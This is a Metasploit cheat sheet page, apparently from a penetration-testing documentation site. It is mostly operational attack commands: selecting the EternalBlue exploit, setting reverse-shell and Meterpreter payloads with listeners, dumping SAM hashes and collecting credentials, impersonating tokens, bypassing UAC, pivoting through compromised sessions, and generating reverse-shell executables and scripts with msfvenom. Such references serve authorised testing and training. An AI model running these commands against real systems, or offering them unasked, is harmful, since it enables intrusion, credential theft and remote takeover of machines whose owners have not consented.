---
title: "Metasploit Cheat Sheet: Modules, Meterpreter and msfvenom"
description: >-
  Metasploit commands for modules, payloads, Meterpreter, privilege checks, sessions, routing and msfvenom executable or script generation.
icon: flask
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Metasploit

## Metasploit — Cheat Sheet

{% hint style="info" %}
**What is Metasploit?**

Metasploit organizes scanners, exploits, payloads, and post-exploitation functions into modules. Each module has its own required options and behavior; inspect its documentation and compatibility before running it.
{% endhint %}

<details open>

<summary>msfconsole Basics</summary>

{% code title="Start without banner" overflow="wrap" %}
```bash
msfconsole -q
```
{% endcode %}

{% code title="Search for exploits (type, platform, name filters)" overflow="wrap" %}
```text
search type:exploit platform:windows name:smb
```
{% endcode %}

{% code title="Select an exploit module" overflow="wrap" %}
```text
use exploit/windows/smb/ms17_010_eternalblue
```
{% endcode %}

{% code title="Show module info, description, and required options" overflow="wrap" %}
```text
info
```
{% endcode %}

{% code title="Show configurable module options" overflow="wrap" %}
```text
show options
```
{% endcode %}

{% code title="Set remote host" overflow="wrap" %}
```text
set RHOSTS 10.10.10.10
```
{% endcode %}

{% code title="Set local (attacker) host" overflow="wrap" %}
```text
set LHOST 10.10.14.2
```
{% endcode %}

{% code title="Set local listening port" overflow="wrap" %}
```text
set LPORT 4444
```
{% endcode %}

{% code title="Set global option (persists across modules)" overflow="wrap" %}
```text
setg LHOST 10.10.14.2
```
{% endcode %}

{% code title="Execute the module" overflow="wrap" %}
```text
run
exploit
```
{% endcode %}

{% code title="Check if target is vulnerable (non-intrusive)" overflow="wrap" %}
```text
check
```
{% endcode %}

{% code title="Deselect current module" overflow="wrap" %}
```text
back
```
{% endcode %}

</details>

<details open>

<summary>Payloads</summary>

{% code title="List compatible payloads for current module" overflow="wrap" %}
```text
show payloads
```
{% endcode %}

{% code title="Set staged Windows x64 Meterpreter reverse shell" overflow="wrap" %}
```text
set payload windows/x64/meterpreter/reverse_tcp
```
{% endcode %}

{% code title="Set staged Linux x86 Meterpreter reverse shell" overflow="wrap" %}
```text
set payload linux/x86/meterpreter/reverse_tcp
```
{% endcode %}

{% code title="HTTPS Meterpreter (encrypted, bypasses some IDS)" overflow="wrap" %}
```text
set payload windows/meterpreter/reverse_https
```
{% endcode %}

{% code title="Start listener for incoming shells (run as job with -j)" overflow="wrap" %}
```text
use multi/handler
set payload windows/x64/meterpreter/reverse_tcp
run -j
```
{% endcode %}

</details>

<details open>

<summary>Meterpreter Commands</summary>

{% code title="System information: hostname, OS, architecture" overflow="wrap" %}
```text
sysinfo
```
{% endcode %}

{% code title="Current user and process ID" overflow="wrap" %}
```text
getuid
getpid
```
{% endcode %}

{% code title="List running processes" overflow="wrap" %}
```bash
ps
```
{% endcode %}

{% code title="Migrate into another process (for stability)" overflow="wrap" %}
```text
migrate <pid>
```
{% endcode %}

{% code title="Drop to a system shell" overflow="wrap" %}
```text
shell
```
{% endcode %}

{% code title="Upload file to target" overflow="wrap" %}
```text
upload /local/file.exe C:\\Windows\\Temp\\file.exe
```
{% endcode %}

{% code title="Download file from target" overflow="wrap" %}
```text
download C:\\Windows\\System32\\SAM /tmp/
```
{% endcode %}

{% code title="Dump local SAM hashes (requires SYSTEM)" overflow="wrap" %}
```text
hashdump
```
{% endcode %}

{% code title="Collect all credential types" overflow="wrap" %}
```text
run post/windows/gather/credentials/credential_collector
```
{% endcode %}

{% code title="Port forward RDP through Meterpreter tunnel" overflow="wrap" %}
```text
portfwd add -l 3389 -p 3389 -r 192.168.1.100
```
{% endcode %}

{% code title="Background session and return to msfconsole" overflow="wrap" %}
```text
background
Ctrl+Z
```
{% endcode %}

</details>

<details open>

<summary>Privilege Escalation</summary>

{% code title="Attempt automatic privilege escalation to SYSTEM" overflow="wrap" %}
```text
getsystem
```
{% endcode %}

{% code title="Suggest local privilege escalation exploits" overflow="wrap" %}
```text
use post/multi/recon/local_exploit_suggester
run
```
{% endcode %}

{% code title="Incognito token impersonation" overflow="wrap" %}
```text
load incognito
list_tokens -u
impersonate_token "NT AUTHORITY\\SYSTEM"
```
{% endcode %}

{% code title="UAC bypass via Event Viewer" overflow="wrap" %}
```text
use exploit/windows/local/bypassuac_eventvwr
set SESSION 1
run
```
{% endcode %}

</details>

<details open>

<summary>Session Management</summary>

{% code title="List active sessions" overflow="wrap" %}
```text
sessions -l
```
{% endcode %}

{% code title="Interact with session 1" overflow="wrap" %}
```text
sessions -i 1
```
{% endcode %}

{% code title="Kill session 1" overflow="wrap" %}
```text
sessions -k 1
```
{% endcode %}

{% code title="Upgrade shell to Meterpreter" overflow="wrap" %}
```text
sessions -u 1
```
{% endcode %}

{% code title="List/kill background jobs" overflow="wrap" %}
```text
jobs -l
jobs -k 1
```
{% endcode %}

</details>

<details open>

<summary>Pivoting &amp; Routing</summary>

{% code title="Meterpreter: forward a local port and remove that mapping" overflow="wrap" %}
```text
portfwd add -l LOCAL_PORT -p INTERNAL_PORT -r INTERNAL_HOST
portfwd delete -l LOCAL_PORT -p INTERNAL_PORT -r INTERNAL_HOST
```
{% endcode %}

{% code title="Route subnet through session 1 (internal network access)" overflow="wrap" %}
```text
route add 192.168.1.0/24 1
```
{% endcode %}

{% code title="Start SOCKS5 proxy via MSF routing" overflow="wrap" %}
```text
use auxiliary/server/socks_proxy
set SRVPORT 1080
set VERSION 5
run -j
```
{% endcode %}

{% code title="Autoroute — automatically add routes for pivoting" overflow="wrap" %}
```text
use post/multi/manage/autoroute
set SESSION 1
run
```
{% endcode %}

</details>

<details open>

<summary>msfvenom Payload Files</summary>

Replace `LHOST` with the reachable listener address and `LPORT` with its port. These are single-stage shell payloads, distinct from staged Meterpreter payloads. Use the matching listener workflow in [Reverse Shells](reverse-shells.md); file delivery is covered in [Post Exploitation](post-exploitation.md).

{% code title="Windows x64 executable" overflow="wrap" %}
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=LHOST LPORT=LPORT -f exe -o reverse.exe
```
{% endcode %}

{% code title="Windows x64 PowerShell script" overflow="wrap" %}
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=LHOST LPORT=LPORT -f psh -o reverse.ps1
```
{% endcode %}

{% code title="Linux x64 ELF executable" overflow="wrap" %}
```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=LHOST LPORT=LPORT -f elf -o reverse
```
{% endcode %}

{% code title="Unix Python command as raw text" overflow="wrap" %}
```bash
msfvenom -p cmd/unix/reverse_python LHOST=LHOST LPORT=LPORT -f raw -o reverse-python.txt
```
{% endcode %}

The raw Python output is a shell command invoking Python, not a standalone Python source file. For the fifth format, DLL, reuse the msfvenom example under DLL Hijacking in [Windows Privilege Escalation](windows-privilege-escalation.md). Source: [Metasploit msfvenom documentation](https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html).

</details>
